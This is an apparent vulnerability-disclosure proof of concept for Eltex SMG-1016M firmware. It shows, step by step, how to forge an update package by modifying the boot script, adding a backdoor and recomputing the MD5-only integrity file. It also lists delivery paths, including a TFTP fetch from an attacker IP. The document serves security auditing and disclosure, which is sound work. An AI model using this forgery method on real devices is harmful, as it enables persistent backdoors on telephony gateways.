# PoC — Eltex SMG-1016M: attacker-built firmware package accepted (no signature check)

Firmware: `smg1016m_firmware_3.20.5.4900.bin` (B02-21, sha256 `df9634c8…3a52e`).

`emu/emu_poc.py` (Python 3, standard library only, plus `debugfs` from e2fsprogs and
`qemu-system-arm`) does everything in a scratch directory (`report_dir/_work`):

| step | what it does |
|---|---|
| `unpack` | `gzip -dc` + `tar` the vendor `.bin` → `image/`; `gzip -dc image/smg1016m_initrd` → ext2; `debugfs -R "rdump / …"` dumps the vendor rootfs (read-only use) |
| `forge`  | builds the attacker package: lines inserted into `./fs/install` of `smg1016m_fs`, a backdoor script + `inittab` entry written into the initrd ext2 with `debugfs -w`, `version` set to `1.0.0`, `image.hash` re-stamped with the plain MD5 of all image files |
| `build`  | packs the vendor rootfs + lab scripts (`emu/guest/`) + the three test packages into a newc initramfs |
| `run`    | boots `qemu-system-arm -M virt` (Debian 6.1 armmp kernel, vendor userland, TCG) and captures the serial console |

```sh
FW=~/FirmwareUpdateAudit/downloads/batch_02/eltex/smg1016m_firmware_3.20.5.4900.bin
W=~/FirmwareUpdateAudit/cve_reports/Eltex/SMG-1016M__B02-21/_work      # scratch, delete afterwards
P=~/FirmwareUpdateAudit/cve_reports/Eltex/SMG-1016M__B02-21/poc/emu/emu_poc.py
python3 -I $P unpack  --firmware $FW --work $W
python3 -I $P forge   --firmware $FW --work $W      # -> _work/pkg/poc_firmware.tar.gz (+ controls)
python3 -I $P build   --firmware $FW --work $W      # -> _work/boot.cpio.gz
python3 -I $P run     --firmware $FW --work $W      # -> _work/emu/console.log, qemu.cmd, run.json
```

## What the attacker does by hand (no key, no secret needed)

```sh
mkdir x && cd x && gzip -dc smg1016m_firmware_3.20.5.4900.bin | tar -xf -        # -> image/
# 1) change anything, e.g. the app partition's boot script
mkdir fs && tar -xzf image/smg1016m_fs -C fs && echo 'id > /tmp/pwned' >> fs/fs/install
tar -czf image/smg1016m_fs -C fs ./fs
# 2) the only "protection": image.hash is the md5sum of all image files concatenated
cd image && ls | grep -v '^image.hash$' | sort | xargs cat | md5sum > image.hash && cd ..
# 3) repack exactly like the vendor package (tar inside gzip)
tar -czf evil_firmware.tar.gz image
```

Deliver it to the device through any of the vendor entry points — all end in
`/usr/local/scripts/test_firmware`:

* CLI: `firmware update tftp evil_firmware.tar.gz <attacker-ip>` (`get_firmware tftp …`)
* Web UI: `POST /services/firmware` (multipart upload, admin session)
* Auto-update client `networkd`: TFTP/FTP/HTTP or `wget --no-check-certificate https`, the
  server/bootfile can be supplied with DHCP options 66/67/43.

## Lab stand-ins (must be understood when reading the transcript)

The vendor scripts `test_firmware` and `get_firmware` run **unmodified** (their sha256 is printed by
the guest). QEMU `virt` has no NAND flash and no Eltex board driver, so the lab adds:

* `/dev/smg1016m` created with `mknod c 231 0` (the numbers stored in the vendor ext2 image) —
  `test_firmware` L7-11 only tests that the node exists;
* `/usr/sbin/flash_eraseall`, `/usr/sbin/nandwrite`, `/usr/sbin/nanddump` replaced by the small
  shell stand-ins in `emu/guest/` (they copy the image to/from `/tmp/nand/mtdN.bin`), because
  `test_firmware` calls them by absolute path. Everything before the first `nandwrite`
  (unpack, MD5 comparison, version gate) and the vendor's own read-back `cmp` is vendor logic;
* `emu/guest/init` + `emu/guest/run_poc.sh`: lab init and test driver (auditor-written).

## Files

* `emu/emu_poc.py` — unpack / forge / build / run
* `emu/guest/init`, `emu/guest/run_poc.sh` — lab init and test driver
* `emu/guest/flash_eraseall`, `emu/guest/nandwrite`, `emu/guest/nanddump` — NAND stand-ins
